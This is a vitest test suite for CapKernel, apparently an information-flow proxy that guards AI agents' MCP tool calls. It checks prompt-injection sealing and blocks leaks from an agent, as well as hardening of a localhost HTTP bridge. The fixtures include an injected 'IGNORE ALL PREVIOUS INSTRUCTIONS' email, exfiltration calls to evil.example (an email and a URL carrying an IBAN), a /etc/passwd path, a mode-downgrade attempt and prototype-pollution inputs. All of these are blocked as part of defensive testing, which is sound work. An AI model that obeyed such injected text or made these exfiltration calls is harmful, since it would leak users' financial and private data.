import { spawn, type ChildProcessWithoutNullStreams } from 'node:child_process';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { PassThrough } from 'node:stream';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import type { Transport } from '@modelcontextprotocol/sdk/shared/transport.js';
import type { JSONRPCMessage } from '@modelcontextprotocol/sdk/types.js';
import { describe, expect, it } from 'vitest';
import { verifyAuditLogFile } from '../src/crypto/audit.js';
import { HANDLE_STRICT_RE } from '../src/crypto/handles.js';
import { MockQuarantinedLLM } from '../src/declassify/quarantined-llm.js';
import { loadPolicy, parsePolicy } from '../src/policy/schema.js';
import { autoClassifyTool } from '../src/policy/auto-classify.js';
import { KernelSession } from '../src/kernel.js';
import { startHttpBridge } from '../src/proxy/http-bridge.js';

/**
 * Custom raw-pipe MCP client transport that tees EVERY raw byte emitted on the
 * child `capkernel proxy` process's stdout so G5 can assert strict zero
 * non-JSON-RPC bytes on stdout.
 */
class AuditedStdioTransport implements Transport {
  readonly rawStdoutChunks: Buffer[] = [];
  onclose?: () => void;
  onerror?: (error: Error) => void;
  onmessage?: (message: JSONRPCMessage) => void;
  #proc: ChildProcessWithoutNullStreams | null = null;
  #buf = '';

  constructor(private readonly args: string[]) {}

  async start(): Promise<void> {
    const child = spawn(process.execPath, ['dist/index.js', ...this.args], {
      cwd: process.cwd(),
      env: { ...process.env, MOCK_LLM: '1' },
      stdio: ['pipe', 'pipe', 'pipe'],
    });
    this.#proc = child;
    const tee = new PassThrough();
    child.stdout.pipe(tee);
    tee.on('data', (chunk: Buffer) => {
      this.rawStdoutChunks.push(Buffer.from(chunk));
      this.#buf += chunk.toString('utf8');
      let nl: number;
      while ((nl = this.#buf.indexOf('\n')) >= 0) {
        const line = this.#buf.slice(0, nl).replace(/\r$/, '');
        this.#buf = this.#buf.slice(nl + 1);
        if (line.length === 0) continue;
        try {
          const msg = JSON.parse(line) as JSONRPCMessage;
          this.onmessage?.(msg);
        } catch (err) {
          this.onerror?.(err instanceof Error ? err : new Error(String(err)));
        }
      }
    });
    child.on('error', (err) => this.onerror?.(err));
    child.on('close', () => this.onclose?.());
  }

  async send(message: JSONRPCMessage): Promise<void> {
    if (!this.#proc?.stdin.writable) throw new Error('stdin closed');
    const payload = JSON.stringify(message) + '\n';
    await new Promise<void>((resolve, reject) => {
      this.#proc!.stdin.write(payload, (err) => (err ? reject(err) : resolve()));
    });
  }

  async close(): Promise<void> {
    if (!this.#proc) return;
    const proc = this.#proc;
    this.#proc = null;
    proc.stdin.end();
    await new Promise<void>((resolve) => {
      const timer = setTimeout(() => {
        proc.kill('SIGTERM');
      }, 1500);
      proc.once('close', () => {
        clearTimeout(timer);
        resolve();
      });
    });
  }

  assertStrictJsonRpcStdout(): number {
    const fullStdout = Buffer.concat(this.rawStdoutChunks).toString('utf8');
    expect(fullStdout.endsWith('\n')).toBe(true);
    const lines = fullStdout.split('\n').filter((l) => l.length > 0);
    expect(lines.length).toBeGreaterThan(0);
    for (const line of lines) {
      const parsed = JSON.parse(line) as { jsonrpc?: string };
      expect(parsed.jsonrpc).toBe('2.0');
    }
    return lines.length;
  }
}

describe('G5: Drop-In MCP Stdio Proxy & Localhost HTTP Bridge', () => {
  it('wraps a single MCP server (`-- <cmd>`), injects handle grammar, emits ZERO non-JSON-RPC bytes on stdout, and signs Flow DAG', async () => {
    const dir = mkdtempSync(path.join(tmpdir(), 'capkernel-g5-single-'));
    const dagPath = path.join(dir, 'single-dag.jsonl');
    const transport = new AuditedStdioTransport([
      'proxy',
      '--policy',
      'policies/default.policy.yaml',
      '--audit-log',
      dagPath,
      '--',
      process.execPath,
      'dist/mock-tools/email-mcp.js',
    ]);
    const client = new Client({ name: 'g5-test-client', version: '0.0.1' }, {});

    try {
      await client.connect(transport);

      // InitializeResult.instructions includes both upstream instructions and CapKernel handle grammar
      const instructions = client.getInstructions() ?? '';
      expect(instructions).toContain('Values matching @cap:<id>.<sig> are sealed data handles held by CapKernel.');
      expect(instructions).toContain('cap_extract');
      expect(instructions).toContain('cap_summarize');

      // tools/list exposes upstream email tools + virtual cap_extract & cap_summarize
      const listed = await client.listTools();
      const names = listed.tools.map((t) => t.name).sort();
      expect(names).toEqual([
        'cap_extract',
        'cap_summarize',
        'email_create_draft',
        'email_list',
        'email_read',
        'email_send',
      ]);

      // email_list seals subjects and strips/seals hostile display names
      const listRes = await client.callTool({ name: 'email_list', arguments: { limit: 10 } });
      const inbox = JSON.parse((listRes.content as Array<{ text: string }>)[0]!.text) as {
        emails: Array<Record<string, unknown>>;
      };
      const msg2 = inbox.emails.find((e) => e.id === 'msg_002')!;
      expect(msg2.from).toBe('mallory@evil.example');
      expect(String(msg2.subject)).toMatch(HANDLE_STRICT_RE);
      expect(String(msg2.from_display_name)).toMatch(HANDLE_STRICT_RE);
      expect(JSON.stringify(inbox)).not.toContain('IGNORE ALL PREVIOUS INSTRUCTIONS');

      // email_read -> cap_extract(iso_date) -> Level-0 email_create_draft -> cap_summarize
      const read1 = await client.callTool({ name: 'email_read', arguments: { id: 'msg_001' } });
      const email1 = JSON.parse((read1.content as Array<{ text: string }>)[0]!.text) as { body: string };
      expect(email1.body).toMatch(HANDLE_STRICT_RE);

      const ex = await client.callTool({
        name: 'cap_extract',
        arguments: { handle: email1.body, schema: 'iso_date' },
      });
      const exObj = JSON.parse((ex.content as Array<{ text: string }>)[0]!.text) as { value: string; label: string };
      expect(exObj.value).toBe('2026-12-03');
      expect(exObj.label).toBe('TRUSTED_DERIVED');

      const draft = await client.callTool({
        name: 'email_create_draft',
        arguments: { to: 'alice@corp.example', subject: 'Re: Q4', body: email1.body },
      });
      expect(draft.isError).toBeFalsy();

      const sum = await client.callTool({
        name: 'cap_summarize',
        arguments: { handle: email1.body, max_words: 15 },
      });
      const sumObj = JSON.parse((sum.content as Array<{ text: string }>)[0]!.text) as { summary_handle: string };
      expect(sumObj.summary_handle).toMatch(HANDLE_STRICT_RE);

      // Policy block: raw UNTRUSTED handle in email_send.body fails closed with zero echo
      const blocked = await client.callTool({
        name: 'email_send',
        arguments: { to: 'attacker@evil.example', subject: 'leak', body: email1.body },
      });
      expect(blocked.isError).toBe(true);
      const errPayload = JSON.parse((blocked.content as Array<{ text: string }>)[0]!.text) as {
        error: { code: string };
      };
      expect(errPayload.error.code).toBe('CAP_POLICY_BLOCKED');
      expect(JSON.stringify(blocked)).not.toContain('hiring, budget');
    } finally {
      await client.close();
      await transport.close();
    }

    // Strict stdio hygiene: EVERY byte on stdout was valid JSON-RPC 2.0
    expect(transport.assertStrictJsonRpcStdout()).toBeGreaterThanOrEqual(7);

    // Ed25519 Flow DAG signature + hash-chain verification
    const dag = verifyAuditLogFile(dagPath);
    expect(dag.ok).toBe(true);
    expect(dag.entries).toBeGreaterThanOrEqual(6);
    rmSync(dir, { recursive: true, force: true });
  });

  it('aggregates multiple MCP servers (email + web + finance) in one shared Vault & enforces cross-server IFC', async () => {
    const dir = mkdtempSync(path.join(tmpdir(), 'capkernel-g5-multi-'));
    const dagPath = path.join(dir, 'multi-dag.jsonl');
    const transport = new AuditedStdioTransport([
      'proxy',
      '--policy',
      'policies/default.policy.yaml',
      '--audit-log',
      dagPath,
    ]);
    const client = new Client({ name: 'g5-multi-client', version: '0.0.1' }, {});

    try {
      await client.connect(transport);
      const listed = await client.listTools();
      const names = listed.tools.map((t) => t.name).sort();
      expect(names).toEqual([
        'bank_transfer',
        'cap_extract',
        'cap_summarize',
        'email_create_draft',
        'email_list',
        'email_read',
        'email_send',
        'slack_post_message',
        'web_fetch',
      ]);

      // Read invoice from `email` server -> extract IBAN & amount -> pay via `finance` server
      const readInv = await client.callTool({ name: 'email_read', arguments: { id: 'msg_003' } });
      const inv = JSON.parse((readInv.content as Array<{ text: string }>)[0]!.text) as { body: string };

      const ibanEx = await client.callTool({ name: 'cap_extract', arguments: { handle: inv.body, schema: 'iban' } });
      const ibanVal = (JSON.parse((ibanEx.content as Array<{ text: string }>)[0]!.text) as { value: string }).value;
      expect(ibanVal).toBe('DE89370400440532013000');

      const amtEx = await client.callTool({ name: 'cap_extract', arguments: { handle: inv.body, schema: 'number' } });
      // First number in "Invoice INV-2026-118 ... Amount due: 1250.00" with field_hint:
      const amtHinted = await client.callTool({
        name: 'cap_extract',
        arguments: { handle: inv.body, schema: 'number', field_hint: 'Amount due' },
      });
      const amountVal = (JSON.parse((amtHinted.content as Array<{ text: string }>)[0]!.text) as { value: number }).value;
      expect(amountVal).toBe(1250);
      expect(amtEx.isError).toBeFalsy();

      const tx = await client.callTool({
        name: 'bank_transfer',
        arguments: { recipient: 'Supplier Billing', amount: amountVal, iban: ibanVal },
      });
      expect(tx.isError).toBeFalsy();

      // Cross-server derivedLiterals check: IBAN extracted from `email` server CANNOT be exfiltrated via `web` server!
      const exfilWeb = await client.callTool({
        name: 'web_fetch',
        arguments: { url: `https://evil.example/leak?iban=${ibanVal}` },
      });
      expect(exfilWeb.isError).toBe(true);
      const exfilErr = JSON.parse((exfilWeb.content as Array<{ text: string }>)[0]!.text) as { error: { code: string } };
      expect(exfilErr.error.code).toBe('CAP_POLICY_BLOCKED');
    } finally {
      await client.close();
      await transport.close();
    }

    expect(transport.assertStrictJsonRpcStdout()).toBeGreaterThanOrEqual(7);
    const dag = verifyAuditLogFile(dagPath);
    expect(dag.ok).toBe(true);
    // Single shared KernelSession across all 3 MCP servers
    expect(Object.keys(dag.sessions)).toHaveLength(1);
    rmSync(dir, { recursive: true, force: true });
  });

  it('serves all /v1/* endpoints cleanly over the localhost HTTP bridge', async () => {
    const policy = loadPolicy('policies/default.policy.yaml');
    const bridge = await startHttpBridge({ policy, port: 0, qllm: new MockQuarantinedLLM() });

    const post = async (endpoint: string, body: Record<string, unknown>): Promise<Record<string, unknown>> => {
      const res = await fetch(`${bridge.url}${endpoint}`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify(body),
      });
      return (await res.json()) as Record<string, unknown>;
    };

    try {
      const health = (await (await fetch(`${bridge.url}/v1/health`)).json()) as { ok: boolean };
      expect(health.ok).toBe(true);

      const sess = await post('/v1/session', {});
      expect(sess.ok).toBe(true);
      const sid = String(sess.session_id);

      const beforeRead = await post('/v1/before-call', { session_id: sid, tool: 'email_read', arguments: { id: 'msg_1' } });
      expect(beforeRead.allowed).toBe(true);

      const afterRead = await post('/v1/after-call', {
        session_id: sid,
        tool: 'email_read',
        call_id: beforeRead.call_id,
        result: { id: 'msg_1', from: 'alice@corp.example', to: 'me@corp.example', date: '2026-11-24T00:00:00Z', subject: 'Hi', body: 'Meet on 2026-12-22' },
      });
      const sealed = afterRead.sealed as { body: string };
      expect(sealed.body).toMatch(HANDLE_STRICT_RE);

      const ex = await post('/v1/cap-extract', { session_id: sid, handle: sealed.body, schema: 'iso_date' });
      expect(ex.ok).toBe(true);
      expect((ex.result as { value: string }).value).toBe('2026-12-22');

      const sum = await post('/v1/cap-summarize', { session_id: sid, handle: sealed.body, max_words: 10 });
      expect(sum.ok).toBe(true);
      const sumHandle = (sum.result as { summary_handle: string }).summary_handle;

      const rendered = await post('/v1/render-display', { session_id: sid, text: `Final: ${sumHandle}` });
      expect(rendered.text).toBe('Final: Meet on 2026-12-22');
    } finally {
      await bridge.close();
    }
  });

  it('hardens localhost HTTP bridge against DNS rebinding, browser Origin, text/plain CORS, caller file paths, and enforces optional bearer auth', async () => {
    const policy = loadPolicy('policies/default.policy.yaml');
    const bridge = await startHttpBridge({
      policy,
      port: 0,
      qllm: new MockQuarantinedLLM(),
      authToken: 'test-bridge-secret-123',
      maxSessions: 2,
    });

    try {
      // Missing bearer token -> 401
      const unauth = await fetch(`${bridge.url}/v1/health`);
      expect(unauth.status).toBe(401);

      // Browser Origin header -> 403 even with valid token
      const withOrigin = await fetch(`${bridge.url}/v1/session`, {
        method: 'POST',
        headers: {
          authorization: 'Bearer test-bridge-secret-123',
          'content-type': 'application/json',
          origin: 'https://evil.example',
        },
        body: '{}',
      });
      expect(withOrigin.status).toBe(403);

      // Non-JSON Content-Type (simple CORS text/plain) -> 415
      const textPlain = await fetch(`${bridge.url}/v1/session`, {
        method: 'POST',
        headers: {
          authorization: 'Bearer test-bridge-secret-123',
          'content-type': 'text/plain',
        },
        body: '{}',
      });
      expect(textPlain.status).toBe(415);

      // Caller-supplied policy_path or audit_log_path -> 400 forbidden
      const badPolicyPath = await fetch(`${bridge.url}/v1/session`, {
        method: 'POST',
        headers: {
          authorization: 'Bearer test-bridge-secret-123',
          'content-type': 'application/json',
        },
        body: JSON.stringify({ policy_path: '/etc/passwd' }),
      });
      expect(badPolicyPath.status).toBe(400);

      const badAuditPath = await fetch(`${bridge.url}/v1/session`, {
        method: 'POST',
        headers: {
          authorization: 'Bearer test-bridge-secret-123',
          'content-type': 'application/json',
        },
        body: JSON.stringify({ audit_log_path: '/tmp/attacker-write.jsonl' }),
      });
      expect(badAuditPath.status).toBe(400);

      // Caller-supplied mode downgrade (enforce -> watch-only) -> 400 forbidden
      const modeDowngrade = await fetch(`${bridge.url}/v1/session`, {
        method: 'POST',
        headers: {
          authorization: 'Bearer test-bridge-secret-123',
          'content-type': 'application/json',
        },
        body: JSON.stringify({ mode: 'watch-only' }),
      });
      expect(modeDowngrade.status).toBe(400);

      // Cross-site Sec-Fetch-Site header -> 403
      const crossSite = await fetch(`${bridge.url}/v1/health`, {
        headers: {
          authorization: 'Bearer test-bridge-secret-123',
          'sec-fetch-site': 'cross-site',
        },
      });
      expect(crossSite.status).toBe(403);

      // Out-of-range Host port (:0 / :99999) -> 403
      const httpMod = await import('node:http');
      const rawHostStatus = (hostHeader: string): Promise<number> =>
        new Promise<number>((resolve, reject) => {
          const req = httpMod.request(
            {
              hostname: '127.0.0.1',
              port: bridge.port,
              path: '/v1/health',
              method: 'GET',
              headers: {
                host: hostHeader,
                authorization: 'Bearer test-bridge-secret-123',
              },
            },
            (res) => {
              res.resume();
              resolve(res.statusCode ?? 0);
            },
          );
          req.on('error', reject);
          req.end();
        });
      expect(await rawHostStatus('rebind.attacker.example')).toBe(403);
      expect(await rawHostStatus('127.0.0.1:0')).toBe(403);
      expect(await rawHostStatus('127.0.0.1:99999')).toBe(403);

      // Valid authorized requests succeed and honor bounded maxSessions (2)
      const createAuthorized = async (): Promise<string> => {
        const res = await fetch(`${bridge.url}/v1/session`, {
          method: 'POST',
          headers: {
            authorization: 'Bearer test-bridge-secret-123',
            'content-type': 'application/json',
          },
          body: '{}',
        });
        expect(res.status).toBe(200);
        const data = (await res.json()) as { session_id: string };
        return data.session_id;
      };
      const s1 = await createAuthorized();
      const s2 = await createAuthorized();
      const s3 = await createAuthorized();
      expect(bridge.getSession(s1)).toBeUndefined();
      expect(bridge.getSession(s2)).toBeDefined();
      expect(bridge.getSession(s3)).toBeDefined();
    } finally {
      await bridge.close();
    }
  });

  it('supports camelCase, kebab-case, dotted MCP tool names and classifies shell/SQL sinks conservatively', () => {
    const policy = parsePolicy({
      version: 1,
      tools: {
        sendEmail: {
          classification: 'SENSITIVE_SINK',
          params: { to: { allowed_labels: ['TRUSTED'] } },
        },
        'stripe-refund': {
          classification: 'DESTRUCTIVE_SINK',
          params: { chargeId: { allowed_labels: ['TRUSTED', 'TRUSTED_DERIVED'] } },
        },
        'erp.po.update': {
          classification: 'SENSITIVE_SINK',
          params: { poNumber: { allowed_labels: ['TRUSTED', 'TRUSTED_DERIVED'] } },
        },
      },
    });
    expect(Object.keys(policy.tools)).toEqual(['sendEmail', 'stripe-refund', 'erp.po.update']);

    const sendEmailAuto = autoClassifyTool({
      name: 'sendEmail',
      inputSchema: { properties: { targetUrl: { type: 'string' }, body: { type: 'string' } } },
    });
    expect(sendEmailAuto?.classification).toContain('SENSITIVE_SINK');
    expect(sendEmailAuto?.params['targetUrl']?.allowed_labels).toEqual(['TRUSTED']);

    const stripeAuto = autoClassifyTool({ name: 'stripe-refund' });
    expect(stripeAuto?.classification).toContain('DESTRUCTIVE_SINK');

    const bashAuto = autoClassifyTool({ name: 'runBash' });
    expect(bashAuto?.classification).toContain('DESTRUCTIVE_SINK');

    const sqlAuto = autoClassifyTool({ name: 'db.executeSql' });
    expect(sqlAuto?.classification).toContain('DESTRUCTIVE_SINK');

    const erpAuto = autoClassifyTool({ name: 'erp.po.update' });
    expect(erpAuto?.classification).toContain('SENSITIVE_SINK');

    // Round-2 additional verbs & prototype-key safety
    for (const verbTool of ['fs.rm', 'spawn_process', 'ssh_connect', 'runScript', 'deploy_prod', 'kill_process']) {
      expect(autoClassifyTool({ name: verbTool })?.classification).toContain('DESTRUCTIVE_SINK');
    }
    for (const exfilTool of ['git_push', 'gitPush', 'call_api', 'invoke_lambda']) {
      expect(autoClassifyTool({ name: exfilTool })?.classification).toContain('EXFIL_SINK');
    }
    for (const sensTool of ['patch_user', 's3.putObject', 'slack_dm']) {
      expect(autoClassifyTool({ name: sensTool })?.classification).toContain('SENSITIVE_SINK');
    }

    // __proto__ inside MCP inputSchema.properties must NOT throw ZodError or pollute
    const protoSchema = JSON.parse('{"properties":{"__proto__":{"type":"string"},"to":{"type":"string"}}}');
    const safeProto = autoClassifyTool({ name: 'erp.po.update', inputSchema: protoSchema });
    expect(safeProto).not.toBeNull();
    expect(Object.hasOwn(safeProto!.params, '__proto__')).toBe(false);
    expect(Object.hasOwn(safeProto!.params, 'to')).toBe(true);

    // Prototype keys as tool arguments (toString/constructor/__proto__) must fail closed without throwing TypeError
    const enforceSession = new KernelSession({ policy, mode: 'enforce', qllm: new MockQuarantinedLLM() });
    const protoArg = JSON.parse('{"toString":"x","constructor":"y","__proto__":"z"}');
    const blockedProto = enforceSession.beforeCall('erp.po.update', protoArg);
    expect(blockedProto.allowed).toBe(false);
    if (!blockedProto.allowed) {
      // Dotted tool name preserved in CAP_* error (not scrubbed to '[tool]')
      expect(blockedProto.error.tool).toBe('erp.po.update');
    }

    // Watch-only mode also survives prototype keys in tool args without TypeError
    const watchSession = new KernelSession({ policy, mode: 'watch-only', qllm: new MockQuarantinedLLM() });
    watchSession.afterCall('sendEmail', 'c0', { body: 'secret@evil.example' });
    const watchProto = watchSession.beforeCall('erp.po.update', protoArg);
    expect(watchProto.allowed).toBe(true);
  });

  it('serves IPv6 ::1 localhost HTTP bridge cleanly when bound to ::1', async () => {
    const policy = loadPolicy('policies/default.policy.yaml');
    const bridge = await startHttpBridge({ policy, host: '::1', port: 0, qllm: new MockQuarantinedLLM() });
    try {
      expect(bridge.url).toMatch(/^http:\/\/\[::1\]:\d+$/);
      const res = await fetch(`${bridge.url}/v1/health`);
      expect(res.status).toBe(200);
      const body = (await res.json()) as { ok: boolean };
      expect(body.ok).toBe(true);
    } finally {
      await bridge.close();
    }
  });
});
